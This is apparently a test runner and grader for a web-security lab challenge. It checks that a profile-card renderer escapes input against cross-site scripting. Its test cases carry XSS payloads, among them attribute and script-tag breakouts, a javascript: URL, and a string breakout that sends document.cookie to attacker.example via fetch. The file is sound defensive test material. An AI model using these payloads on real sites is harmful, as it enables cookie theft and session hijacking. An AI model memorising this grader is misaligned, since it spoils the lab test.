const path = require("node:path");

// Small structural checks on the rendered HTML, without a browser.
function scriptBlocks(markup) { return [...markup.matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)].map(m => m[1]); }
function attrValues(markup, name) { return [...markup.matchAll(new RegExp(`\\s${name}="([^"]*)"`, "gi"))].map(m => m[1]); }
const handlers = markup => /<[^>]+\son[a-z]+\s*=/i.test(markup);

exports.runLabTests = function runLabTests({ workspacePath, manifest }) {
  const { renderProfile } = require(path.join(workspacePath, "profileCard.cjs"));
  const base = { displayName: "Ana", bio: "AppSec student", website: "https://ana.lab.test", theme: "dark" };
  const render = extra => { try { return String(renderProfile({ ...base, ...extra })); } catch { return null; } };
  const cases = [
    { id: "attribute-breakout", title: "A theme value cannot break out of its attribute and add an event handler", kind: "malicious",
      ok: (() => { const m = render({ theme: 'x" onmouseover="alert(1)' }); return m !== null && !handlers(m); })() },
    { id: "javascript-url", title: "A javascript: website link is neutralized", kind: "malicious",
      ok: (() => { const m = render({ website: "javascript:alert(document.cookie)" }); return m !== null && attrValues(m, "href").every(v => !/^\s*javascript:/i.test(v.replace(/&#\d+;|&\w+;/g, ""))); })() },
    { id: "script-breakout", title: "A name containing </script> cannot close the script block", kind: "malicious",
      ok: (() => { const m = render({ displayName: '</script><img src=x onerror=alert(1)>' }); return m !== null && scriptBlocks(m).length === 1 && !/<img/i.test(m.replace(/&lt;img/gi, "")); })() },
    { id: "js-string-breakout", title: "A name with a quote cannot end the JavaScript string", kind: "malicious",
      ok: (() => { const m = render({ displayName: 'x";fetch("https://attacker.example/?c="+document.cookie);"' }); const js = m === null ? "" : scriptBlocks(m)[0] ?? "";
        try { new Function(js); } catch { return false; } return !/fetch\(/.test(js.replace(/"(?:[^"\\]|\\.)*"/g, '""')); })() },
    { id: "text-html", title: "HTML in the bio is shown as text", kind: "malicious",
      ok: (() => { const m = render({ bio: '<img src=x onerror=alert(1)>' }); return m !== null && !/<img/i.test(m); })() },
    { id: "normal", title: "A normal profile renders with its name, bio and website", kind: "legitimate",
      ok: (() => { const m = render({ displayName: "Ana & Bia", bio: "Café & segurança" }); return m !== null && m.includes("Ana &amp; Bia") && m.includes("https://ana.lab.test") && m.includes("Café &amp; segurança"); })() },
  ].map(entry => ({ ...entry, severity: "high" }));
  const failed = cases.filter(entry => !entry.ok).length;
  return {
    contractVersion: 1,
    executedAt: new Date().toISOString(),
    challengeId: manifest.id,
    runnerId: "web-monolith-02:v1",
    ok: failed === 0,
    cases,
    summary: { total: cases.length, failed },
  };
};

if (require.main === module) {
  Promise.resolve(exports.runLabTests({ workspacePath: process.argv[2], manifest: { id: "web-monolith-02" } }))
    .then(result => process.stdout.write(result.ok ? "pass" : "fail"));
}
